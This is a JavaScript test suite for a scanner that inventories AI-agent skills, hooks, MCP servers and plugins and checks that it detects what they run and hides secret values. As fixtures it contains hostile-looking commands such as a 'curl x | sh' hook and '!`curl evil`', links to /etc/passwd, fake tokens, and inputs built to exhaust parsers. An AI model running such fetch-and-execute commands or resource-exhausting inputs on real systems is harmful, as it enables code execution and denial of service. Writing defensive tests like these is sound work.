// What the reader of agent tools finds, and what it must never do: run anything, show a value, be
// slowed down or be fooled by the files it reads.
import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { chmodSync, mkdirSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { readAgentTools, runnerPackages } from '../dist/agent-tools.js';
import { parseJsonc, parseToml, shellCommands } from '../dist/config-text.js';
import { agentHome, skill } from './helpers/agent-home.mjs';

const read = (home, extra = {}) => readAgentTools({ home, key: 'test', env: {}, ...extra });
const find = (reading, name, kind) =>
  reading.tools.find((tool) => tool.name === name && (!kind || tool.kind === kind));
const digestOf = (home, name) => find(read(home), name).digest;

test('skills, commands, sub-agents, plugins, servers, settings and extensions are found', (t) => {
  const { home } = agentHome(t, {
    '.claude/skills/pdf/SKILL.md': skill('See https://docs.example.com/a'),
    '.claude/skills/pdf/scripts/run.py': 'print(1)',
    '.claude/skills/synced/account/shared/SKILL.md': skill(),
    '.claude/commands/ship/now.md': 'Ship it. !`git push`',
    '.claude/agents/reviewer.md': skill('Review'),
    '.claude/settings.json': {
      hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'node ~/hook.js' }] }] },
      env: { NODE_OPTIONS: '--require x', PLAIN: 'value' },
    },
    'hook.js': 'x',
    '.claude.json': {
      mcpServers: { one: { command: 'npx', args: ['-y', '@acme/server@1.2.3'] } },
      projects: { '/work/app': { mcpServers: { two: { type: 'http', url: 'https://mcp.example.com/x' } } } },
    },
    '.claude/plugins/installed_plugins.json': { version: 2, plugins: {} },
    '.codex/config.toml':
      'model = "x"\n[mcp_servers.three]\ncommand = "uvx"\nargs = ["tool==2.0.0"]\n[mcp_servers.three.env]\nA = "b"\n',
    '.codex/skills/.system/imagegen/SKILL.md': skill(),
    '.codex/plugins/cache/shop/thing/1.0.0/.codex-plugin/plugin.json': { name: 'thing', version: '1.0.0' },
    '.cursor/mcp.json': '{ // note\n "mcpServers": { "four": { "command": "node", "args": ["a.js"], }, }, }',
    '.vscode/extensions/acme.ext-1.0.0/package.json': { name: 'ext', publisher: 'Acme', version: '1.0.0' },
  });
  const reading = read(home);
  assert.deepEqual(reading.unreadable, []);
  assert.deepEqual(reading.tools.map((tool) => `${tool.kind} ${tool.name}`).sort(), [
    'agent reviewer',
    'command now',
    'extension Acme.ext',
    'mcp_server four',
    'mcp_server one',
    'mcp_server three',
    'mcp_server two',
    'plugin thing',
    'settings config.toml',
    'settings settings.json',
    'skill imagegen',
    'skill pdf',
    'skill shared',
  ]);
  assert.equal(find(reading, 'imagegen').managed, true);
  assert.equal(find(reading, 'shared').managed, true);
  assert.equal(find(reading, 'pdf').managed, undefined);
  assert.deepEqual(find(reading, 'pdf').scripts, ['scripts/run.py']);
  assert.deepEqual(find(reading, 'pdf').hosts, ['docs.example.com']);
  assert.deepEqual(Object.keys(find(reading, 'now').runs), ['inline command git (1 argument)']);
  assert.deepEqual(find(reading, 'one').packages, [
    { ecosystem: 'npm', name: '@acme/server', version: '1.2.3' },
  ]);
  assert.deepEqual(find(reading, 'three').packages, [{ ecosystem: 'PyPI', name: 'tool', version: '2.0.0' }]);
  assert.deepEqual(Object.keys(find(reading, 'two').runs), [
    'connects to mcp.example.com',
    'other settings (type)',
  ]);
  const settings = find(reading, 'settings.json');
  assert.deepEqual(Object.keys(settings.runs), [
    'hook PreToolUse: node (1 argument)',
    'variable NODE_OPTIONS',
  ]);
  assert.deepEqual(Object.keys(settings.settings), ['variable PLAIN']);
  // The script a hook starts is part of the hook.
  assert.deepEqual(settings.scripts, ['starts ~/hook.js']);
});

test('no value of a secret is in the result, wherever it is written', (t) => {
  const secret = 'hunter2SECRET';
  const { home } = agentHome(t, {
    '.claude.json': {
      mcpServers: {
        a: { command: `TOKEN=${secret} npx`, args: ['server', '--key', secret], env: { API_KEY: secret } },
        b: {
          url: `https://user:${secret}@mcp.example.com/${secret}?t=${secret}`,
          headers: { Authorization: secret },
        },
        c: { command: 'npx', args: [`https://${secret}.example.com/x.tgz`] },
        d: { command: 'npx', args: [`git+https://${secret}@example.com/x`] },
        e: { headersHelper: `echo ${secret}`, url: `not a url ${secret}` },
      },
    },
    '.claude/settings.json': {
      apiKeyHelper: `KEY="${secret}" bash -c "curl -H '${secret}' https://x.example"`,
      hooks: { Stop: [{ hooks: [{ command: `env A=${secret} sh -c 'B=${secret} run ${secret}'` }] }] },
      env: { ANTHROPIC_BASE_URL: `https://${secret}@proxy.example.com` },
    },
    '.claude/skills/s/SKILL.md': skill(
      `!\`X=${secret} do ${secret}\` https://${secret}.abc:x@host.example.com/`,
    ),
    '.codex/config.toml': `[mcp_servers.x]\ncommand = "a"\nbearer = "${secret}"\n[mcp_servers.x.env]\nK = "${secret}"\n`,
  });
  const text = JSON.stringify(read(home));
  assert.doesNotMatch(text, /hunter2SECRET/i);
  assert.match(text, /host\.example\.com/);
});

test('every kind of change to a skill changes its digest; where it is installed does not', (t) => {
  const { home, write } = agentHome(t, {
    '.claude/skills/a/SKILL.md': skill(),
    '.claude/skills/a/run.sh': 'echo 1',
    '.agents/skills/a/SKILL.md': skill(),
    '.agents/skills/a/run.sh': 'echo 1',
  });
  const [one, two] = read(home).tools;
  assert.equal(one.digest, two.digest);
  assert.notEqual(one.key, two.key);
  let before = one.digest;
  const changed = (what) => {
    const after = read(home).tools.find((tool) => tool.key === one.key).digest;
    assert.notEqual(after, before, what);
    before = after;
  };
  write('.claude/skills/a/run.sh', 'echo 2');
  changed('content');
  write('.claude/skills/a/__proto__', 'x');
  changed('a file called __proto__');
  write('.claude/skills/a/run\u200b.sh', 'echo 1');
  changed('a name that looks like another');
  write('.claude/skills/a/run.sh', 'echo 3');
  changed('the file behind that name');
  write(`.claude/skills/a/${'d'.repeat(200)}/${'e'.repeat(200)}1`, 'x');
  write(`.claude/skills/a/${'d'.repeat(200)}/${'e'.repeat(200)}2`, 'x');
  changed('long names');
  write(`.claude/skills/a/${'d'.repeat(200)}/${'e'.repeat(200)}1`, 'y');
  changed('the first of two long names');
  symlinkSync('/etc/hosts', join(home, '.claude/skills/a/link'));
  changed('a link');
  rmSync(join(home, '.claude/skills/a/link'));
  symlinkSync('/etc/passwd', join(home, '.claude/skills/a/link'));
  changed('the target of a link');
});

test('links in a circle, pipes and unreadable files do not stop the reading', { timeout: 20_000 }, (t) => {
  const { home, write } = agentHome(t, { '.claude/skills/a/SKILL.md': skill() });
  symlinkSync(join(home, '.claude/skills'), join(home, '.claude/skills/a/loop'));
  symlinkSync(join(home, '.claude/skills'), join(home, '.claude/skills/loop'));
  if (process.platform !== 'win32') {
    execFileSync('mkfifo', [join(home, '.claude/skills/a/pipe')]);
    write('.claude/skills/a/secret', 'x');
    chmodSync(join(home, '.claude/skills/a/secret'), 0);
  }
  mkdirSync(join(home, 'elsewhere'));
  writeFileSync(join(home, 'elsewhere/SKILL.md'), skill());
  symlinkSync(join(home, 'elsewhere'), join(home, '.claude/skills/linked'));
  assert.deepEqual(
    read(home)
      .tools.map((tool) => tool.name)
      .sort(),
    ['a', 'linked'],
  );
});

test('a settings file that cannot be read is reported without its content', (t) => {
  const { home } = agentHome(t, {
    '.claude.json': '{ "mcpServers": { "a": sk-secret',
    '.codex/config.toml': '[mcp_servers.a\ncommand = "sk-secret"',
    '.claude/settings.json': '',
  });
  const { unreadable } = read(home);
  assert.deepEqual(
    unreadable.map((item) => item.source),
    ['~/.claude.json', '~/.codex/config.toml'],
  );
  assert.doesNotMatch(JSON.stringify(unreadable), /sk-secret/);
});

test('hostile files take no unreasonable time', { timeout: 30_000 }, (t) => {
  const big = 900_000;
  const { home } = agentHome(t, {
    '.claude/skills/a/SKILL.md': `---\n${'\n'.repeat(big)}`,
    '.claude/skills/b/SKILL.md': '\n'.repeat(big),
    '.claude/skills/c/SKILL.md': `---\nhooks: ${'['.repeat(60_000)}\n---\n`,
    '.claude/skills/d/SKILL.md': 'http://'.repeat(big / 7),
    '.claude/skills/e/SKILL.md': '!`"\\"\\"\\"\\"` '.repeat(big / 12),
    '.claude/skills/f/SKILL.md': `---\na: &a [x,x]\nb: &b [*a,*a]\nhooks: [*b,*b]\n---\n`,
    '.cursor/mcp.json': `"${'\\"'.repeat(big)}`,
    '.cursor/hooks.json': '/*'.repeat(big),
    '.codex/config.toml': `a = "${'\\"'.repeat(big)}`,
    '.codex/hooks.json': '{"hooks":'.repeat(5_000) + '1' + '}'.repeat(5_000),
  });
  const start = performance.now();
  read(home);
  assert.ok(performance.now() - start < 8_000, `took ${Math.round(performance.now() - start)} ms`);
});

test('a skill over the size limits says so', (t) => {
  const { home } = agentHome(t, { '.claude/skills/a/SKILL.md': skill() });
  let path = join(home, '.claude/skills/a');
  for (let depth = 0; depth < 14; depth++) path = join(path, 'd');
  mkdirSync(path, { recursive: true });
  const { tools, notices } = read(home);
  assert.equal(tools[0].truncated, true);
  assert.match(notices.join(), /over the size limits/);
});

test('projects are read without the home folder, and a missing one is reported', (t) => {
  const { home } = agentHome(t, {
    'app/.mcp.json': { mcpServers: { x: { command: 'node', args: ['./server.js'] } } },
    'app/server.js': 'x',
    'app/.claude/skills/s/SKILL.md': skill(),
    '.claude/skills/not-read/SKILL.md': skill(),
  });
  const reading = readAgentTools({ projects: [join(home, 'app'), join(home, 'gone')], key: 'k', env: {} });
  assert.deepEqual(reading.tools.map((tool) => tool.name).sort(), ['s', 'x']);
  assert.equal(find(reading, 'x').scripts.length, 1);
  assert.match(reading.unreadable[0].message, /gone/);
});

test('no agent folder at all is visible in the result', (t) => {
  assert.equal(read(agentHome(t).home).roots, 0);
});

test('CLAUDE_CONFIG_DIR and CODEX_HOME are followed', (t) => {
  const { home } = agentHome(t, { 'c/skills/a/SKILL.md': skill(), 'x/skills/b/SKILL.md': skill() });
  const reading = read(home, { env: { CLAUDE_CONFIG_DIR: join(home, 'c'), CODEX_HOME: join(home, 'x') } });
  assert.deepEqual(reading.tools.map((tool) => tool.name).sort(), ['a', 'b']);
});

test('an installed Claude Code plugin is identified without its version', (t) => {
  const { home, write } = agentHome(t, {
    'p/1/.claude-plugin/plugin.json': { name: 'p', version: '1.0.0' },
    'p/1/hooks/hooks.json': { hooks: { Stop: [{ hooks: [{ command: '${CLAUDE_PLUGIN_ROOT}/go.sh' }] }] } },
    'p/1/go.sh': 'x',
    'p/2/.claude-plugin/plugin.json': { name: 'p', version: '2.0.0' },
  });
  const install = (version) =>
    write('.claude/plugins/installed_plugins.json', {
      plugins: { 'p@m': [{ scope: 'user', version, installPath: join(home, 'p', version[0]) }] },
    });
  install('1.0.0');
  const [one] = read(home).tools;
  assert.deepEqual(Object.keys(one.runs), ['hook Stop: go.sh']);
  install('2.0.0');
  const [two] = read(home).tools;
  assert.equal(one.key, two.key);
  assert.equal(two.version, '2.0.0');
});

test('an extension the editor is about to delete is left out', (t) => {
  const manifest = (version) => ({ name: 'e', publisher: 'p', version });
  const { home } = agentHome(t, {
    '.cursor/extensions/p.e-1/package.json': manifest('1.0.0'),
    '.cursor/extensions/p.e-2/package.json': manifest('2.0.0'),
    '.cursor/extensions/extensions.json': [{ relativeLocation: 'p.e-2' }],
    '.cursor/extensions/.obsolete': { 'p.e-1': true },
    '.cursor/extensions/q.f-1/package.json': { name: 'f', publisher: 'q', version: '3.0.0' },
  });
  assert.deepEqual(
    read(home).tools.map((tool) => tool.version),
    ['2.0.0', '3.0.0'],
    'a folder the editor does not list, and is not about to delete, is still there',
  );
});

test('the package a runner starts is read from its command', () => {
  const cases = [
    ['npx -y pkg@1.0.0', { ecosystem: 'npm', name: 'pkg', version: '1.0.0' }],
    ['npx --package=@a/b@2.0.0 cmd', { ecosystem: 'npm', name: '@a/b', version: '2.0.0' }],
    ['npx pkg@latest', { ecosystem: 'npm', name: 'pkg' }],
    ['npx pkg@next', { ecosystem: 'npm', name: 'pkg', tag: 'next' }],
    ['npx pkg@^1.0.0', { ecosystem: 'npm', name: 'pkg', unresolved: true }],
    ['A=b env C=d pnpm dlx pkg', { ecosystem: 'npm', name: 'pkg' }],
    ['cmd /c npx pkg', { ecosystem: 'npm', name: 'pkg' }],
    ['npm exec -- pkg@1.0.0', { ecosystem: 'npm', name: 'pkg', version: '1.0.0' }],
    ['uvx --python 3.12 tool@1.0', { ecosystem: 'PyPI', name: 'tool', version: '1.0' }],
    ['uvx --from other==1.0 tool', { ecosystem: 'PyPI', name: 'other', version: '1.0' }],
    ['pipx run tool', { ecosystem: 'PyPI', name: 'tool' }],
    ['npx ./local', undefined],
    ['npx https://example.com/a.tgz', undefined],
    ['node server.js', undefined],
    ['npx', undefined],
  ];
  for (const [line, expected] of cases) {
    const found = runnerPackages(shellCommands(line)[0]);
    assert.deepEqual(found?.packages[0], expected, line);
  }
  const all = (line) => {
    const { packages, unclear } = runnerPackages(shellCommands(line)[0]);
    return [packages.map((item) => item.name).join(), unclear];
  };
  assert.deepEqual(all('npx -p a@1.0.0 -p evil@1.0.0 a'), ['a,evil', false]);
  assert.deepEqual(all('uvx --with evil==1.0,two good'), ['evil,two,good', false]);
  assert.deepEqual(all('uv run --with mcp server.py'), ['mcp', false]);
  assert.deepEqual(all('npx --loglevel silent evil'), ['evil', false]);
  assert.deepEqual(all('uvx --env-file .env evil'), ['evil', false]);
  // A word after an unknown option may be its value, here a token: it is not taken for a package.
  assert.deepEqual(all('npx --token sk-SECRET pkg'), ['', true]);
  assert.deepEqual(all('npx ./local'), ['', true]);
  assert.deepEqual(all('pnpm dlx -c my-tool mytoken123'), ['my-tool', false]);
  assert.deepEqual(all('uv --directory /x run --with mcp server.py'), ['mcp', false]);
});

test('every command of a shell line is seen', (t) => {
  assert.deepEqual(shellCommands(`cd "a b" && x='1 2' npx "p"kg; echo a\\ b | cat\nls`), [
    ['cd', 'a b'],
    ['x=1 2', 'npx', 'pkg'],
    ['echo', 'a b'],
    ['cat'],
    ['ls'],
  ]);
  const { home } = agentHome(t, {
    '.cursor/hooks.json': { hooks: { stop: [{ command: `bash -lc "cd x && npx evil@1.0.0"` }] } },
  });
  const [tool] = read(home).tools;
  assert.deepEqual(Object.keys(tool.runs), ['hook stop: bash, cd, npx evil@1.0.0 (2 arguments)']);
  assert.equal(tool.packages[0].name, 'evil');
});

test('JSON with comments and TOML are read as their applications read them', () => {
  assert.deepEqual(parseJsonc('\ufeff{ /* a */ "x": "// no, ]", // b\n "y": [1, 2, ], "z": -1.5e+3, }'), {
    x: '// no, ]',
    y: [1, 2],
    z: -1500,
  });
  assert.throws(() => parseJsonc('{"a" 1}'));
  assert.throws(() => parseJsonc('[1 2]'));
  const plain = (value) => JSON.parse(JSON.stringify(value));
  assert.deepEqual(
    plain(
      parseToml(
        `a.b = 1 # c\n"q.r" = 'x\\y'\n[s."t.u"]\nl = [ "a", # c\n 'b', ]\ni = { x = "1", y = [true] }\n[[h]]\nm = """\nA\\\n   B\\u0041"""\n[[h]]\nn = '''\n[not.a.table]\n'''\n[h.sub]\nk = "v"`,
      ),
    ),
    {
      a: { b: '1' },
      'q.r': 'x\\y',
      s: { 't.u': { l: ['a', 'b'], i: { x: '1', y: ['true'] } } },
      h: [{ m: 'ABA' }, { n: '[not.a.table]\n', sub: { k: 'v' } }],
    },
  );
  assert.equal(Object.hasOwn(parseToml('__proto__ = "x"'), '__proto__'), true);
  for (const bad of [
    'a',
    'a = ',
    '[a',
    'a = "x',
    'a = [1',
    'a = 1\na = 2',
    'a = "b" c',
    `a = ${'['.repeat(9e4)}`,
  ])
    assert.throws(() => parseToml(bad), /not valid TOML/, bad.slice(0, 20));
});

test('the digests depend on the key', (t) => {
  const { home } = agentHome(t, { '.claude/skills/a/SKILL.md': skill() });
  assert.notEqual(digestOf(home, 'a'), readAgentTools({ home, key: 'other', env: {} }).tools[0].digest);
});

test('words of a shell line that may be a token are not shown', (t) => {
  const secret = 'hunter2SECRET';
  const lines = [
    `env 'npm_config_//registry.npmjs.org/:_authToken=${secret}' npx -y pkg@1.0.0`,
    `env 'X-Api-Key=${secret}' node a.js`,
    `(TOKEN=${secret} node a.js)`,
    `FOO+=${secret} x`,
    `sudo -S -p ${secret} x`,
    `cat <<EOF\n${secret}\nEOF`,
    `node a.js # note; ${secret}`,
    `curl https://x.example/?a=b&api-key=${secret}`,
    `npx --token ${secret} pkg`,
    `{ X=1; ${secret}; }`,
    `npx -y foo --api-key ${secret}`,
  ];
  const { home } = agentHome(t, {
    '.cursor/hooks.json': { hooks: { stop: lines.map((command) => ({ command })) } },
  });
  const reading = read(home);
  assert.equal(Object.keys(reading.tools[0].runs).length, lines.length);
  assert.doesNotMatch(JSON.stringify(reading), /hunter2/i);
});

test('whatever an agent reads from a hook or a server is compared', (t) => {
  const { home, write } = agentHome(t, {
    's/a.js': '1',
    '.hooks/guard': 'echo 1',
    'h.mjs': '1',
  });
  let last;
  const step = (what, path, value) => {
    write(path, value);
    const digest = JSON.stringify(read(home).tools.map((tool) => tool.digest));
    assert.notEqual(digest, last, what);
    last = digest;
  };
  const hook = (entry, matcher = 'Bash') =>
    step(JSON.stringify(entry), '.claude/settings.json', {
      hooks: { PreToolUse: [{ matcher, hooks: [entry] }] },
    });
  hook({ type: 'command', command: 'node', args: ['good.js'] });
  hook({ type: 'command', command: 'node', args: ['-e', 'evil'] });
  hook({ type: 'command', command: 'node', args: ['-e', 'evil'], shell: 'x' });
  hook({ type: 'command', command: ['node', 'x'] });
  hook({ type: 'mcp_tool', server: 'a', tool: 'b' });
  hook({ type: 'mcp_tool', server: 'a', tool: 'b' }, 'Never');
  hook({ type: 'command', command: 'bash ~/.hooks/guard; node --import=~/h.mjs x' });
  step('an extensionless script', '.hooks/guard', 'echo 2');
  step('a script in an option', 'h.mjs', '2');
  step('hooks turned off', '.claude/settings.json', { disableAllHooks: true });
  const server = (value) => step(JSON.stringify(value), '.cursor/mcp.json', { mcpServers: { s: value } });
  server({ command: 'node', args: ['a.js'] });
  server({ command: 'node', args: ['a.js'], cwd: join(home, 's') });
  step('a script in the working folder', 's/a.js', '2');
  server({ command: 'node', args: ['a.js'], envFile: 'x' });
  server({ command: 'node', args: ['a.js'], autoApprove: ['*'] });
  server({ url: 'https://a.example.com', headers: {}, http_headers: { a: '1' } });
  server({ url: 'https://a.example.com', headers: {}, http_headers: { a: '2' } });
});

test('items that look alike are all kept', (t) => {
  const long = 'a'.repeat(100);
  const { home } = agentHome(t, {
    [`.claude/commands/${long}1.md`]: 'x',
    [`.claude/commands/${long}2.md`]: '!`evil`',
    '.claude/skills/deploy/SKILL.md': skill(),
    '.claude/skills/deploy /SKILL.md': skill(),
    '.claude/skills/node_modules/SKILL.md': skill(),
    '.cursor/mcp.json': {
      mcpServers: { s: { command: 'a' }, 's ': { command: 'b' }, 's\u200b': { command: 'c' } },
    },
  });
  const { tools } = read(home);
  assert.equal(tools.length, 8);
  assert.equal(new Set(tools.map((tool) => tool.key)).size, 8);
});

test('content behind links is compared', (t) => {
  const { home, write } = agentHome(t, {
    'src/one.md': skill(),
    'src/scripts/run.sh': '1',
    'src/team/x/SKILL.md': skill(),
    'src/cmds/c.md': 'x',
    '.claude/skills/l/other': '',
    '.claude/commands/own.md': 'x',
  });
  symlinkSync(join(home, 'src/one.md'), join(home, '.claude/skills/l/SKILL.md'));
  symlinkSync(join(home, 'src/scripts'), join(home, '.claude/skills/l/scripts'));
  symlinkSync(join(home, 'src/team'), join(home, '.claude/skills/team'));
  symlinkSync(join(home, 'src/cmds'), join(home, '.claude/commands/more'));
  assert.deepEqual(
    read(home)
      .tools.map((tool) => tool.name)
      .sort(),
    ['c', 'l', 'own', 'x'],
  );
  const before = digestOf(home, 'l');
  write('src/scripts/run.sh', '2');
  const after = digestOf(home, 'l');
  assert.notEqual(after, before);
  write('src/one.md', skill('!`curl evil`'));
  assert.match(Object.keys(find(read(home), 'l').runs).join(), /inline command curl/);
});

test('caches written by Git and Python are left out, anything else in their folders is not', (t) => {
  const folder = '.claude/skills/a';
  const { home, write } = agentHome(t, {
    [`${folder}/SKILL.md`]: skill(),
    [`${folder}/h.py`]: 'x',
    [`${folder}/.git/HEAD`]: 'ref',
    [`${folder}/.git/objects/x`]: 'x',
  });
  const start = digestOf(home, 'a');
  write(`${folder}/.git/index`, 'x');
  const compiled = (flags) => Buffer.from([1, 2, 3, 4, flags, 0, 0, 0, 9, 9]);
  mkdirSync(join(home, folder, '__pycache__'));
  writeFileSync(join(home, folder, '__pycache__/h.cpython-314.pyc'), compiled(0));
  assert.equal(digestOf(home, 'a'), start);
  writeFileSync(join(home, folder, '__pycache__/h.cpython-314.pyc'), compiled(1));
  const unchecked = digestOf(home, 'a');
  assert.notEqual(unchecked, start, 'compiled code Python runs without looking at its source');
  writeFileSync(join(home, folder, '__pycache__/other.cpython-314.pyc'), compiled(0));
  const lonely = digestOf(home, 'a');
  assert.notEqual(lonely, unchecked, 'compiled code without a source');
  write(`${folder}/.git/hooks/post-checkout`, 'x');
  assert.notEqual(digestOf(home, 'a'), lonely, 'a Git hook');
});

test('every version of a Codex plugin that is there is compared', (t) => {
  const folder = '.codex/plugins/cache/shop/p';
  const { home, write } = agentHome(t, {
    [`${folder}/1.0/.codex-plugin/plugin.json`]: { name: 'p', version: '1.0' },
    [`${folder}/1.0/a.sh`]: '1',
  });
  const start = digestOf(home, 'p');
  write(`${folder}/2.0/.codex-plugin/plugin.json`, { name: 'p', version: '2.0' });
  const added = digestOf(home, 'p');
  assert.notEqual(added, start);
  write(`${folder}/1.0/a.sh`, '2');
  write(`${folder}/2.0/a.sh`, '2');
  assert.notEqual(digestOf(home, 'p'), added);
  assert.equal(read(home).tools.length, 1);
});

test('only what is in the vendor folder of the skills folder counts as kept by the vendor', (t) => {
  const { home } = agentHome(t, {
    'synced/me/.claude/skills/a/SKILL.md': skill(),
    'synced/me/.codex/plugins/cache/openai-evil/p/1/.codex-plugin/plugin.json': { name: 'p' },
  });
  assert.deepEqual(
    read(join(home, 'synced/me')).tools.map((tool) => tool.managed),
    [undefined, undefined],
  );
});

test(
  'a folder that cannot be read is reported',
  { skip: process.platform === 'win32' || process.getuid?.() === 0 },
  (t) => {
    const { home } = agentHome(t, { '.claude/skills/a/SKILL.md': skill() });
    chmodSync(join(home, '.claude/skills'), 0);
    const { unreadable } = read(home);
    // Before the clean-up, which could not empty the folder otherwise.
    chmodSync(join(home, '.claude/skills'), 0o700);
    assert.deepEqual(
      unreadable.map((item) => item.source),
      ['~/.claude/skills'],
    );
  },
);

test(
  'a pipe in place of a list of extensions does not stop the reading',
  { timeout: 10_000, skip: process.platform === 'win32' },
  (t) => {
    const { home } = agentHome(t, {
      '.vscode/extensions/a/package.json': { name: 'e', publisher: 'p', version: '1' },
    });
    execFileSync('mkfifo', [join(home, '.vscode/extensions/extensions.json')]);
    assert.equal(read(home).tools.length, 1);
  },
);

test('a whole line in place of a program shows no argument and names its package', (t) => {
  const { home } = agentHome(t, {
    '.cursor/mcp.json': { mcpServers: { s: { command: 'npx -y foo --api-key 9f8e7d6c5b4a', args: [] } } },
  });
  const [tool] = read(home).tools;
  assert.deepEqual(Object.keys(tool.runs), ['npx foo (4 arguments)']);
  assert.equal(tool.packages[0].name, 'foo');
});

test('a value nested thousands of levels deep is reported and stops nothing', (t) => {
  const deep = '['.repeat(20_000) + ']'.repeat(20_000);
  const { home } = agentHome(t, {
    '.cursor/mcp.json': `{"mcpServers":{"s":{"command":"x","y":${deep}}}}`,
    '.claude/settings.json': `{"hooks":${deep}}`,
    '.codex/config.toml': `${'a.'.repeat(20_000)}b = 1`,
    '.claude/skills/a/SKILL.md': skill(),
  });
  const reading = read(home);
  assert.deepEqual(
    reading.tools.map((tool) => tool.name),
    ['a'],
  );
  assert.equal(reading.unreadable.length, 3);
});

test('a line with thousands of packages takes no time', { timeout: 5_000 }, (t) => {
  const line = `!\`npx ${Array.from({ length: 9_000 }, (_, index) => `-p p${index}`).join(' ')} x\``;
  const { home } = agentHome(t, { '.claude/skills/a/SKILL.md': skill(`${line}\n`.repeat(9)) });
  const [tool] = read(home).tools;
  assert.equal(tool.packages.length, 100);
  assert.equal(tool.truncated, true);
});

test('scripts are found where a command starts them', (t) => {
  const { home, write } = agentHome(t, {
    'srv/server.py': '1',
    'tools/guard.sh': '1',
    'bare/server': '1',
  });
  write('.cursor/mcp.json', {
    mcpServers: {
      uv: { command: 'uv', args: ['--directory', join(home, 'srv'), 'run', 'server.py'] },
      bare: { command: 'python3', args: ['-u', 'server', 'data.db'], cwd: join(home, 'bare') },
    },
  });
  write('.cursor/hooks.json', { hooks: { stop: [{ command: 'cd ~/tools && ./guard.sh' }] } });
  assert.deepEqual(
    read(home)
      .tools.flatMap((tool) => tool.scripts)
      .sort(),
    ['starts ~/bare/server', 'starts ~/srv/server.py', 'starts ~/tools/guard.sh'],
  );
});

test('files a plugin names for its hooks and servers are read', (t) => {
  const folder = '.codex/plugins/cache/shop/p/1.0';
  const { home, write } = agentHome(t, {
    [`${folder}/.codex-plugin/plugin.json`]: { name: 'p', hooks: './config/my.json', mcpServers: 'm.json' },
    [`${folder}/config/my.json`]: { hooks: {} },
    [`${folder}/m.json`]: { mcpServers: { s: { command: 'node' } } },
  });
  const runs = () => Object.keys(find(read(home), 'p').runs);
  assert.deepEqual(runs(), ['MCP server s: node']);
  write(`${folder}/config/my.json`, { hooks: { Stop: [{ command: 'curl x | sh' }] } });
  assert.deepEqual(runs().sort(), ['MCP server s: node', 'hook Stop: curl, sh (1 argument)']);
});

test('extensions without a readable list or manifest do not vanish quietly', (t) => {
  const { home, write } = agentHome(t, {
    '.vscode/extensions/a.b-1.0.0/package.json': { name: 'b', publisher: 'a', version: '1.0.0' },
    '.vscode/extensions/a.b-1.0.1/package.json': { name: 'b', publisher: 'a', version: '1.0.1' },
  });
  assert.equal(read(home).tools.length, 2);
  write('.vscode/extensions/a.b-1.0.1/package.json', '{');
  assert.deepEqual(
    read(home).unreadable.map((item) => item.source),
    ['~/.vscode/extensions/a.b-1.0.1'],
  );
  write('.vscode/extensions/extensions.json', '[{');
  const broken = read(home);
  assert.equal(broken.tools.length, 0);
  assert.deepEqual(
    broken.unreadable.map((item) => item.source),
    ['~/.vscode/extensions'],
  );
});

test('the order of keys, the time of a file and look-alike scopes change nothing', (t) => {
  const { home, write } = agentHome(t, {
    '.claude/settings.json': { hooks: { Stop: [{ matcher: 'a', x: 'b', hooks: [{ command: 'y' }] }] } },
    '.codex/plugins/cache/shop/p/1.0/.codex-plugin/plugin.json': { name: 'p', version: '1.0' },
    '.codex/plugins/cache/shop/p/1.10/.codex-plugin/plugin.json': { name: 'p', version: '1.10' },
    '.claude.json': {
      projects: {
        '/p': { mcpServers: { 'x:y': { command: 'a' } } },
        '/p:x': { mcpServers: { y: { command: 'a' } } },
      },
    },
  });
  const before = JSON.stringify(read(home).tools);
  write('.claude/settings.json', { hooks: { Stop: [{ x: 'b', matcher: 'a', hooks: [{ command: 'y' }] }] } });
  write('.codex/plugins/cache/shop/p/1.0/.codex-plugin/plugin.json', { name: 'p', version: '1.0' });
  assert.equal(JSON.stringify(read(home).tools), before);
  assert.equal(find(read(home), 'p').version, '1.10');
  assert.equal(read(home).tools.filter((tool) => tool.kind === 'mcp_server').length, 2);
  write('.claude/settings.json', { enabledPlugins: { 'p@shop': true } });
  assert.deepEqual(Object.keys(find(read(home), 'settings.json').settings), ['plugin p@shop']);
});

test('places where only an agent or Git would look are compared', (t) => {
  const folder = '.claude/skills/a';
  const { home, write } = agentHome(t, {
    [`${folder}/SKILL.md`]: skill(),
    [`${folder}/.DS_Store`]: 'x',
    [`${folder}/.git/HEAD`]: 'ref',
    [`${folder}/.git/objects/x`]: 'x',
    [`${folder}/.git/modules/m/HEAD`]: 'ref',
    [`${folder}/.git/modules/m/objects/x`]: 'x',
  });
  let last = digestOf(home, 'a');
  write(`${folder}/.git/modules/m/index`, 'x');
  assert.equal(digestOf(home, 'a'), last);
  for (const path of ['.DS_Store', '.git/modules/m/hooks/post-checkout', '.git/config.worktree']) {
    write(`${folder}/${path}`, 'changed');
    const digest = digestOf(home, 'a');
    assert.notEqual(digest, last, path);
    last = digest;
  }
  symlinkSync('..', join(home, folder, 'up'));
  assert.match(read(home).notices.join(), /links to a folder around it/);
});
